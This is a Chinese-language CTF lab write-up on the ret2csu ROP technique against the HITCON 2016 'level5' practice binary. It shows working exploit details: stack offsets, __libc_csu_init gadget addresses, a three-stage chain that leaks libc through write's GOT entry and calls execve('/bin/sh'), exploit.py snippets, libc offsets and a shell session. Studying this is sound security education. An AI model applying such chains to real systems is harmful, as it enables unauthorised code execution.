# ret2csu（HITCON 2016 level5）

> 中级 ROP。64 位、NX、No PIE、无 canary；程序里没有 `pop rdi/rsi/rdx`，借 `__libc_csu_init` 的两段 gadget 设置参数，分三次调用 `write`、`read`、`execve`。

## 1. 题目与来源

- 教程：[CTF Wiki · 中级 ROP · ret2csu](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/#ret2csu)
- 样本：`ctf-wiki/ctf-challenges` 仓库 `pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5/`，commit `18d67d158d0729fca20597723c763f475f7968cd`。

| 文件 | 大小 | SHA-256 |
| --- | ---: | --- |
| [`level5`](level5) | 8696 | `16c4c3a872b2cf50dfead622fee7f2087fe5472882a8179dc67eda7b7c2e7ab6` |
| [`level5.c`](level5.c) | 268 | `561a330fe5c1ac94b94c09d7ef577e7cbbcb1a294800962b7ff943451081e4fb` |

上游的 `level5.py`、`level5.i64` 和 glibc 2.23 未纳入；本机 gcc 11.4 + glibc 2.35 编译的 64 位程序已经没有 `__libc_csu_init`（`nm` 无符号、`objdump` 无 `pop r15`），所以使用 2016 年的原始二进制，它在本机 2.35 上能正常运行。

## 2. 样本与防护

```text
ELF 64-bit LSB executable, x86-64, dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, not stripped
```

| 项目 | 结果 |
| --- | --- |
| Arch | amd64-64-little |
| RELRO | Partial RELRO |
| Stack | No canary found |
| NX | NX enabled |
| PIE | No PIE (0x400000) |

NX 禁止执行栈/`.bss` 里的 shellcode；No PIE 让代码和 GOT 地址固定；无 canary 可以直接覆盖返回地址。

## 3. 漏洞与偏移

```c
void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}
```

`buf` 在 `rbp-0x80`，保存的 `rbp` 在 `+0x80`，返回地址在 `+0x88`。cyclic 实测：

```text
0x7fffffffdad8: 0x6261616b6261616a  0x6261616d6261616c
saved rbp  0x6261616962616168 -> cyclic_find(0x62616168) = 0x80
ret addr   0x6261616b6261616a -> cyclic_find(0x6261616a) = 0x88
```

注意 `cyclic(200)` 默认按 4 字节生成 pattern，要取 8 字节值的低 4 字节来查；若用 `n=8` 去查 4 字节 pattern，会按 8 字节 pattern 搜索，得到错误的 `0x755256c`。

## 4. csu gadget

```asm
40061a: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
400600: mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
40060d: add rbx,1; cmp rbx,rbp; jne 400600
400616: add rsp,8; pop rbx/rbp/r12/r13/r14/r15; ret
```

- `r13 -> rdx`，`r14 -> rsi`，`r15d -> edi`；`r12` 是“函数指针所在的地址”，`rbx=0` 时调用 `[r12]`。
- 令 `rbx=0`、`rbp=1`，`call` 返回后 `rbx+1 == rbp`，跳出循环，落到收尾代码。
- `r15d` 只写 `edi`，依赖零扩展得到 `rdi`；本题地址在低 32 位内，没问题。
- 收尾会 `add rsp,8` 再弹 6 个寄存器，所以调用后要补 `0x38 = 8 + 6*8` 字节。

一帧栈布局：

```text
'A' * 0x88
0x40061a
rbx=0, rbp=1, r12, r13, r14, r15
0x400600
0x38 字节填充
ret
```

## 5. 三段链

| 阶段 | 调用 | r12 | r13 | r14 | r15 | 返回 |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | `write(1, write_got, 8)` | `write_got` | `8` | `write_got` | `1` | `main` |
| 2 | `read(0, bss, 16)` | `read_got` | `16` | `bss` | `0` | `main` |
| 3 | `execve(bss+8, 0, 0)` | `bss` | `0` | `0` | `bss+8` | — |

关键地址：`write_got=0x601018`、`read_got=0x601020`、`bss=0x601040`、`main=0x400587`。

第二段之后发送 `p64(execve_addr) + b"/bin/sh\x00"`，bss 开头存函数指针，`bss+8` 存字符串。

## 6. exploit.py

[`exploit.py`](exploit.py) 用 `csu()` 拼一帧，三次调用：

```python
csu(0, 1, write_got, 8,  write_got, 1, main_addr)
csu(0, 1, read_got, 16, bss,       0, main_addr)
csu(0, 1, bss,      0,  0,         bss + 8, main_addr)
```

泄漏后按本机 glibc 2.35 算地址：

| 符号 | offset |
| --- | ---: |
| `write` | `0x114940` |
| `read` | `0x1148a0` |
| `execve` | `0xeafc0` |

## 7. 实测

### 7.1 csu 寄存器

第一段 payload 在 `0x40061a` 的栈：

```text
0x0  0x1
0x601018  0x8
0x601018  0x1
0x400600  0x4242424242424242
```

到 `0x400600` 时 `rbx=0`、`rbp=1`、`r12=0x601018`、`r13=8`、`r14=0x601018`、`r15=1`；执行三条 `mov` 后：

```text
rdi = 0x1
rsi = 0x601018
rdx = 0x8
=> call *(%r12,%rbx,8)
```

### 7.2 泄漏与 shell

```text
[*] leak write = 0x7f7e3936c940
[*] libc base  = 0x7f7e39258000
[*] execve     = 0x7f7e39342fc0
$ id
uid=1000(jyl1st) gid=1000(jyl1st) ...
$ pwd
/mnt/e/课程/.../labs/medium/ret2csu
$ whoami
jyl1st
```

校验：`0x7f7e3936c940 - 0x114940 = 0x7f7e39258000`，页对齐；`execve - base = 0xeafc0`。ASLR 每次运行地址不同，脚本每次重新泄漏。

## 8. 结论与局限

- csu gadget 补上了 `rdx/rsi/rdi` 的控制；三段链依次泄漏 libc、写 bss、调 `execve`，没有硬编码 libc 基址。
- 现代 gcc/glibc 编译的程序已无 `__libc_csu_init`，ret2csu 依赖旧二进制或程序里恰好存在的等价 gadget。
- `r15d` 只能控制 `rdi` 低 32 位；目标地址超过 4 GB 时该 gadget 不能直接用于第一个参数。
- 只在本机 WSL 验证；换远程环境要重新取 `write`、`execve` 偏移。

## 9. 截图

截图放在 `screenshots/` 下：

| 文件 | 内容 |
| --- | --- |
| [`screenshots/ret2csu_01_checksec.png`](screenshots/ret2csu_01_checksec.png) | `file level5`、`checksec level5`、`ldd level5` |
| [`screenshots/ret2csu_02_offset_cyclic.png`](screenshots/ret2csu_02_offset_cyclic.png) | cyclic 崩溃现场，`$rsp` 的 `0x6261616b6261616a`，`cyclic_find` 得 `0x88` |
| [`screenshots/ret2csu_03_csu_registers.png`](screenshots/ret2csu_03_csu_registers.png) | gdb 在 `0x40061a`/`0x400600` 的栈与寄存器：`rbx=0`、`rbp=1`、`r12/r13/r14/r15`，以及 `rdi/rsi/rdx` |
| [`screenshots/ret2csu_04_leak_and_shell.png`](screenshots/ret2csu_04_leak_and_shell.png) | `python3 exploit.py` 输出的 leak、libc base、execve，以及 shell 里 `id`、`pwd`、`whoami` |
